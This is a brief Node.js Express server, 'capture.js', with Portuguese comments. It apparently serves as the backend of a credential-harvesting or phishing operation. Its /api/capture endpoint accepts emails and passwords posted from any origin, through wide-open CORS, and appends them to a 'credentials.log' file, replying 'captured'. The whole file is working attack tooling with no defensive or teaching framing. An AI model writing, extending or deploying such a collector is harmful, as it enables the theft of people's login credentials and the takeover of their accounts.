// capture.js
const express = require('express');
const fs = require('fs');
const app = express();

app.use(express.json());

// Adicione headers de CORS para permitir que o navegador leia a resposta
app.use((req, res, next) => {
    res.header('Access-Control-Allow-Origin', '*');
    res.header('Access-Control-Allow-Methods', 'GET, POST, PUT, DELETE, OPTIONS');
    res.header('Access-Control-Allow-Headers', 'Content-Type, Authorization');
    next();
});

app.post('/api/capture', (req, res) => {
    const { email, password, timestamp, source } = req.body;
    
    const logEntry = {
        email,
        password,
        timestamp: timestamp || new Date().toISOString(),
        source: source || 'unknown'
    };

    // Garante que o diretório existe
    const logFile = 'credentials.log';
    fs.appendFileSync(logFile, JSON.stringify(logEntry) + '\n');

    res.status(200).json({ status: 'captured' });
});

app.listen(3001, () => console.log('Capture service running on 3001'));
